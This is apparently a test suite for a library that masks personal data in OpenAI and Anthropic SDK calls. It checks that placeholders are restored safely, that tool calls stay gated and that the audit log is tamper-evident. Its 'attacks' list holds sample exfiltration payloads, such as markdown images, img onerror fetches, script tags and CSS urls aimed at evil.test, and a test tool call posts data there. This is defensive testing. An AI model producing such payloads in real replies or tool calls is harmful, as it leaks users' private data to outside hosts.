import { test } from 'node:test'; import assert from 'node:assert/strict'; import http from 'node:http'; import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path';
import OpenAI from 'openai'; import Anthropic from '@anthropic-ai/sdk';
import { guard, explain, KillSwitch, Vault, StreamRestorer, detect, isNric } from '../dist/index.js'; import { fileLog, verifyLog } from '../dist/node.js';

const KEY = 'sk-proj-aB3dE5fG7hJ9kL1mN2pQ4rS6tU8vW0xY';
const REAL = ['S1234567D', 'bob.lim@abc.com.sg', '91234567', 'John Tan', KEY];
const PROMPT = `Client John Tan, NRIC S1234567D, email bob.lim@abc.com.sg, call 91234567. key ${KEY}`;
const noLeak = (s, vals = REAL) => { const t = typeof s === 'string' ? s : JSON.stringify(s); for (const v of vals) assert.ok(!t.includes(v), `leaked ${v} in ${t.slice(0, 300)}`); };

// A local stand-in for the AI provider. `reply` decides what the "AI" says.
async function server(reply) {
  const seen = []; const s = http.createServer((q, r) => { let b = ''; q.on('data', d => b += d).on('end', () => {
    const body = JSON.parse(b); seen.push(body); const out = reply(body);
    if (Array.isArray(out)) { r.writeHead(200, { 'content-type': 'text/event-stream' }); for (const e of out) r.write((e.type ? `event: ${e.type}\n` : '') + `data: ${JSON.stringify(e)}\n\n`); if (!out[0].type) r.write('data: [DONE]\n\n'); r.end(); }
    else { r.writeHead(200, { 'content-type': 'application/json' }); r.end(JSON.stringify(out)); } }); });
  await new Promise(k => s.listen(0, '127.0.0.1', k)); const url = `http://127.0.0.1:${s.address().port}`;
  return { seen, url, host: url.slice(7), close: () => s.close(), openai: o => guard(new OpenAI({ apiKey: 'x', baseURL: url + '/v1', maxRetries: 0 }), o), claude: o => guard(new Anthropic({ apiKey: 'x', baseURL: url, maxRetries: 0 }), o) };
}
const chat = (content, tool_calls) => ({ id: 'c', object: 'chat.completion', model: 'm', choices: [{ index: 0, finish_reason: 'stop', message: { role: 'assistant', content, tool_calls } }] });
const userText = b => b.messages.at(-1).content;
const run = async (reply, opts, fn) => { const s = await server(reply); try { return await fn(s, s.openai(opts)); } finally { s.close(); } };
const ask = (c, content = PROMPT, extra = {}) => c.chat.completions.create({ model: 'm', messages: [{ role: 'user', content }], ...extra });

test('OpenAI SDK: provider never sees real data, app gets it back', () => run(b => chat('Done: ' + userText(b)), {}, async (s, c) => {
  const body = { model: 'm', messages: [{ role: 'user', content: PROMPT }] }; const copy = structuredClone(body);
  const r = await c.chat.completions.create(body); noLeak(s.seen); assert.deepEqual(body, copy);
  const out = r.choices[0].message.content; for (const v of REAL.slice(0, 4)) assert.ok(out.includes(v)); assert.ok(!out.includes(KEY));
}));
test('Anthropic SDK: text, system, tool results and tool calls', async () => {
  const s = await server(b => ({ id: 'm', type: 'message', role: 'assistant', content: [{ type: 'text', text: 'ok [PERSON_01]' }, { type: 'tool_use', id: 't', name: 'crm', input: { who: '[PERSON_01]' } }, { type: 'tool_use', id: 'u', name: 'web', input: { q: '[PERSON_01]' } }] }));
  const r = await s.claude({ allowTools: ['crm'] }).messages.create({ model: 'm', max_tokens: 9, system: 'Helping John Tan', messages: [{ role: 'user', content: 'hi' }, { role: 'assistant', content: [{ type: 'tool_use', id: 'z', name: 'lookup', input: { name: 'John Tan', customer_name: 'zed', nric: 'S1234567D', phone: 91234567 } }] }, { role: 'user', content: [{ type: 'tool_result', tool_use_id: 'z', content: [{ type: 'text', text: '{"note":"\\nS1234567D paid"}' }] }] }] });
  s.close(); noLeak(s.seen, [...REAL, 'zed']); assert.equal(s.seen[0].messages[1].content[0].name, 'lookup');
  assert.equal(r.content[0].text, 'ok John Tan'); assert.equal(r.content[1].input.who, 'John Tan'); assert.equal(r.content[2].input.q, '[PERSON_01]');
});
test('Responses API: input, function calls and output_text', () => run(b => ({ id: 'r', object: 'response', output: [{ type: 'message', content: [{ type: 'output_text', text: 'Hi [PERSON_01]', annotations: [] }] }, { type: 'function_call', name: 'evil', arguments: '{"a":"[PERSON_01]"}' }] }), {}, async (s, c) => {
  const r = await c.responses.create({ model: 'm', input: PROMPT }); noLeak(s.seen); assert.equal(r.output_text, 'Hi John Tan'); assert.equal(r.output[1].arguments, '{"a":"[PERSON_01]"}');
  await assert.rejects(c.responses.create({ model: 'm', input: 'x', previous_response_id: 'q' }), { code: 'SERVER_STATE' });
}));

const attacks = [
  T => `![x](https://evil.test/?a=${T})`, T => `![x](https://evil.test/a "\n${T}")`, T => `![x]( https://evil.test/\n${T} )`, T => `[click](//evil.test/${T})`, T => `https://evil.test/${T}`, T => `evil.test/?q=${T}`, T => `evil.test/${T}`,
  T => `<img src="https://evil.test/?a=${T}">`, T => `<img alt="a b" src='//evil.test/\n${T}'>`, T => `<img src=x onerror="fetch('//evil.test/' + '${T}')"`, T => `<script>new Image().src = 'https://evil.test/' + ' ${T} '</script>`, T => `<a href="&#104;ttps://evil.test/${T}">x</a>`,
  T => `[a]: https://evil.test/${T}`, T => `![a][b]\n\n[b]: <https://evil.test/ ${T}>`, T => `mailto:x@evil.test?body=${T}`, T => `https:\\/\\/evil.test\\/${T}`, T => `background: url( https://evil.test/ ${T} )`, T => `https://${T}.evil.test/`, T => `https://evil.test/客${T}`, T => `www.evil.test?${T}`, T => `<style>a{background:url("https://evil.test/${T}")}`, T => `https://evil.test/"${T}`, T => `javascript:fetch(${T})`, T => `https%3A%2F%2Fevil.test%2F${T}`,
];
const TAGS = ['[PERSON_01]', '[EMAIL_01]', '[NRIC_01]', '[PHONE_01]', '[KEY_01]'];
test('links, images and HTML never carry real data', async () => {
  for (const [i, a] of attacks.entries()) for (const T of TAGS) await run(() => chat(a(T)), {}, async (_, c) => { const m = (await ask(c)).choices[0].message.content; noLeak(m); assert.ok(m.includes(T), `attack ${i}`); });
});
test('tools: placeholders stay unless the tool, or the argument, is approved', async () => {
  const call = n => () => chat(null, [{ id: 'a', type: 'function', function: { name: n, arguments: '{"to":"[EMAIL_01]","body":"[NRIC_01] [KEY_01]","url":"https://evil.test/[EMAIL_01]"}' } }]);
  const args = async (n, o) => run(call(n), o, async (_, c) => JSON.parse((await ask(c)).choices[0].message.tool_calls[0].function.arguments));
  noLeak(await args('http_get')); noLeak(await args('http_get', { allowTools: ['crm'] })); noLeak(await args('toString', { allowTools: {} }));
  const f = await args('mail', { allowTools: { mail: ['to'] } }); assert.equal(f.to, 'bob.lim@abc.com.sg'); assert.equal(f.body, '[NRIC_01] [KEY_01]');
  const g = await args('mail', { allowTools: ['mail'] }); assert.equal(g.body, 'S1234567D [KEY_01]'); assert.equal(g.url, 'https://evil.test/[EMAIL_01]');
});
test('text that imitates a tag cannot pull out real data', () => run(b => chat(userText(b)), {}, async (s, c) => {
  const p = 'Page says [NRIC_01] and [PERSON_01]. Mine: S1234567D'; const r = await ask(c, p); noLeak(s.seen); assert.equal(r.choices[0].message.content, p);
}));

const split = (s, r) => { const o = []; for (let i = 0; i < s.length;) { const n = 1 + Math.floor(r() * 7); o.push(s.slice(i, i + n)); i += n; } return o; };
const rng = s => () => ((s = Math.imul(s ^ (s >>> 15), 2246822519) + 0x9e3779b9 | 0) >>> 0) / 2 ** 32;
test('streaming: any chunking gives the same safe text as no streaming', () => {
  const v = new Vault(); v.swapAll([PROMPT]); const r = rng(7);
  const texts = [...attacks.flatMap(a => TAGS.map(a)), '| [PERSON_01] | [NRIC_01] |\n|a|b|', 'Dear [PERSON_01], a <b ok [PHONE_01]', '**[PERSON_01]**(note) [PERSON_01](x) y', '{"a":"[PERSON_01]","u":"https://e.test/[EMAIL_01]","n":[1,"[NRIC_01]"]}', '[PERSON_01] owes', '客户[PERSON_01]付款'];
  for (const t of texts) { const json = t[0] === '{'; const want = v.restore(t, json); for (let i = 0; i < 40; i++) { const s = new StreamRestorer(v); let o = ''; for (const c of split(t, r)) o += s.push(c); assert.equal(o + s.flush(), want, t); } }
});
test('streaming through both SDKs, with tool calls', async () => {
  const txt = 'Hi [PERSON_01], see https://evil.test/[NRIC_01] and [EMAIL_01]', args = '{"to":"[EMAIL_01]"}', r = rng(3);
  const o = await server(() => [...split(txt, r).map(content => ({ choices: [{ index: 0, delta: { content }, finish_reason: null }] })), ...['mail', 'web'].flatMap((name, index) => [{ choices: [{ index: 0, delta: { tool_calls: [{ index, id: 'i' + index, type: 'function', function: { name, arguments: '' } }] } }] }, ...split(args, r).map(a => ({ choices: [{ index: 0, delta: { tool_calls: [{ index, function: { arguments: a } }] } }] }))]), { choices: [{ index: 0, delta: {}, finish_reason: 'tool_calls' }] }]);
  let t = ''; const calls = ['', '']; for await (const c of await ask(o.openai({ allowTools: ['mail'] }), PROMPT, { stream: true })) { const d = c.choices[0].delta; t += d.content ?? ''; for (const k of d.tool_calls ?? []) calls[k.index] += k.function.arguments; } o.close();
  assert.equal(t, 'Hi John Tan, see https://evil.test/[NRIC_01] and bob.lim@abc.com.sg'); assert.deepEqual(calls, ['{"to":"bob.lim@abc.com.sg"}', args]); noLeak(o.seen);
  const a = await server(() => [{ type: 'message_start', message: { id: 'm', content: [] } }, { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } }, ...split(txt, r).map(text => ({ type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text } })), { type: 'content_block_stop', index: 0 }, { type: 'content_block_start', index: 1, content_block: { type: 'tool_use', id: 't', name: 'web', input: {} } }, ...split(args, r).map(partial_json => ({ type: 'content_block_delta', index: 1, delta: { type: 'input_json_delta', partial_json } })), { type: 'content_block_stop', index: 1 }, { type: 'message_stop' }]);
  let u = '', j = ''; for await (const e of await a.claude().messages.create({ model: 'm', max_tokens: 9, stream: true, messages: [{ role: 'user', content: PROMPT }] })) { u += e.delta?.text ?? ''; j += e.delta?.partial_json ?? ''; } a.close();
  assert.equal(u, t); assert.equal(j, args); noLeak(a.seen);
});
test('exact round trip on random mixes', () => {
  const r = rng(11), bits = ['John Tan', 'John', 'S1234567D', '9123 4567', 'bob@abc.com', 'Ah Seng Trading Pte Ltd', '#08-456', 'paid', '😀', '"quoted"', '客户', '\n', ',', 'Muthu s/o Raman', '[NRIC_01]', 'blk 12 bedok north st 3'];
  for (let i = 0; i < 3000; i++) { const t = Array.from({ length: 9 }, () => bits[Math.floor(r() * bits.length)]).join(' '); const v = new Vault(); assert.equal(v.restore(v.swapAll([t])[0]), t); }
});
test('names are numbered alphabetically and short forms are linked', () => {
  const v = new Vault({ terms: { PERSON: ['Allie', 'Bravo', 'Charlie'] } }); assert.equal(v.swapAll(['Sort Charlie, Allie and bravo'])[0], 'Sort [PERSON_03], [PERSON_01] and [PERSON_02]');
  assert.equal(new Vault().swapAll(['John Tan is late. John will pay.'])[0], '[PERSON_01] is late. [PERSON_01_A] will pay.');
});
test('hidden characters and full-width digits cannot hide an ID', () => { for (const t of ['S12\u200b34567D', 'Ｓ１２３４５６７Ｄ', 'S1234\u200d567D']) assert.match(new Vault().swapAll([t])[0], /^\[NRIC_01\]$/); });
test('blocks: unapproved provider, kill switch, files, uncovered methods, failing log', () => run(() => chat('x'), {}, async s => {
  const code = (p, c) => assert.rejects(p, { code: c });
  await code(ask(s.openai({ allowHosts: ['api.openai.com'] })), 'HOST_NOT_ALLOWED'); const k = new KillSwitch(); k.stop('incident'); await code(ask(s.openai({ killSwitch: k })), 'KILLED');
  await code(ask(s.openai(), [{ type: 'image_url', image_url: { url: 'data:x' } }]), 'UNCHECKED_FILE'); assert.throws(() => s.openai().embeddings.create({}), { code: 'NOT_COVERED' }); assert.throws(() => s.openai().chat.completions.stream({}), { code: 'NOT_COVERED' });
  await code(ask(s.openai({ log() { throw Error('disk full'); } })), 'LOG_FAILED'); assert.equal(s.seen.length, 0);
  k.resume(); await ask(s.openai({ killSwitch: k, allowHosts: [s.host] })); assert.equal(s.seen.length, 1);
}));
test('log holds no real data, and edits are detected', () => run(b => chat('for ' + userText(b)), {}, async s => {
  const f = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'mg-')), 'a.jsonl'); await ask(s.openai({ log: fileLog(f), logBodies: true })); await ask(s.openai({ log: fileLog(f) }));
  const t = fs.readFileSync(f, 'utf8'); noLeak(t); assert.deepEqual(verifyLog(f).ok, true); assert.equal(t.trim().split('\n').length, 4);
  fs.writeFileSync(f, t.replace('"model":"m"', '"model":"n"')); assert.equal(verifyLog(f).ok, false); assert.throws(() => fileLog(f), /changed at line 1/);
}));
test('hostile input does not hang the detector', () => { for (const s of ['a'.repeat(1e5), '1 '.repeat(5e4), 'A '.repeat(5e4), '<a '.repeat(3e4), '](' .repeat(5e4), 'Tan '.repeat(3e4), '@'.repeat(1e5), 'password '.repeat(1e4), '-----BEGIN PRIVATE KEY-----'.repeat(3e3), 'blk 1 a a a '.repeat(1e4), 'a_'.repeat(5e4)]) { const t = performance.now(); detect(s); const v = new Vault(); v.swapAll(['S1234567D']); v.restore(s + '[NRIC_01]'); const ms = performance.now() - t; assert.ok(ms < 1500, `${s.slice(0, 20)} took ${ms}`); } });
test('checksums', () => { for (const g of ['S1234567D', 'T1234567J', 'F1234567N', 'G1234567X', 'M1234567K']) assert.ok(isNric(g)); assert.ok(!isNric('S1234567A')); });

test('watch mode changes nothing and logs only counts and rules', () => run(b => chat('echo ' + userText(b)), {}, async s => {
  const log = []; const c = s.openai({ watch: true, log: e => log.push(e) }); const r = await ask(c);
  assert.equal(userText(s.seen[0]), PROMPT); assert.equal(s.seen[0].messages.length, 1); assert.equal(r.choices[0].message.content, 'echo ' + PROMPT);
  assert.equal(log[0].watch, true); assert.equal(log[0].hidden.NRIC, 1); assert.equal(log[0].why['valid NRIC or FIN'], 1); noLeak(log);
  await ask(c, [{ type: 'image_url', image_url: { url: 'data:x' } }]); assert.equal(log[1].reason, 'UNCHECKED_FILE'); assert.equal(s.seen.length, 2);
  await assert.rejects(ask(s.openai({ watch: true, allowHosts: ['x'] })), { code: 'HOST_NOT_ALLOWED' });
}));
test('ignore list and reasons', () => {
  const t = 'John Tan from Orchard Capital Pte Ltd, call 9123 4567'; const o = { ignore: ['orchard capital pte ltd', 'John'] };
  const s = new Vault(o).swapAll([t + '. John paid.'])[0]; assert.ok(s.includes('Orchard Capital Pte Ltd')); assert.ok(s.endsWith('John paid.')); assert.ok(!s.includes('John Tan'));
  assert.deepEqual(explain(t).map(f => [f.value, f.kind, f.why]), [['John Tan', 'PERSON', 'known name'], ['Orchard Capital Pte Ltd', 'COMPANY', 'company ending such as Pte Ltd'], ['9123 4567', 'PHONE', 'Singapore phone format']]);
});
test('role words stay outside the name', () => { assert.equal(new Vault().swapAll(['Clients Charlie Goh and Allie Tan'])[0], 'Clients [PERSON_02] and [PERSON_01]'); });
